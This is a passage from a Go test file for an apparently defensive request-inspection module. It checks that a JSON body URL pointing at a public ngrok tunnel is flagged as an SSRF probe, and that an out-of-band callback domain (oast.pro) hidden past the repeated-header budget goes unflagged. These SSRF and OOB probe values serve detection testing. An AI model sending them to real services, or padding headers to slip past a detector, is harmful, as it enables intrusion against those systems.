		map[string]string{"cookie": "sid=distinct-body-oob", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.85", ClientIPResolved: true},
	)
	must.True(decDist.BufferBody)
	bodyDecDist := srvDistinctBody.EvaluateHTTPBody(rcDist, []byte(`{"url":"https://demo.ngrok-free.app/hook"}`), false)
	is.Equal(HTTPActionContinue, bodyDecDist.Action)
	is.Equal("public_tunnel", rcDist.SSRFReason)
	is.Equal("body", rcDist.SSRFSurface)
	is.True(rcDist.SSRFObserveOnly)
	is.Equal(1, signalMetricCount(t, srvDistinctBody, "ssrf_probe"))

	// 9. Repeated header lines share the maxOOBHeaderCount budget.
	repeated := make([]string, maxOOBHeaderCount+5)
	for i := range repeated {
		repeated[i] = "benign-value-padding"
	}
	repeated[len(repeated)-1] = "late.oast.pro"
	is.False(inspectQueryAndHeadersForOOB("/ok", map[string]string{"x-custom": "primary-benign-val"}, map[string][]string{"x-custom": repeated}, "").suspicious)
}
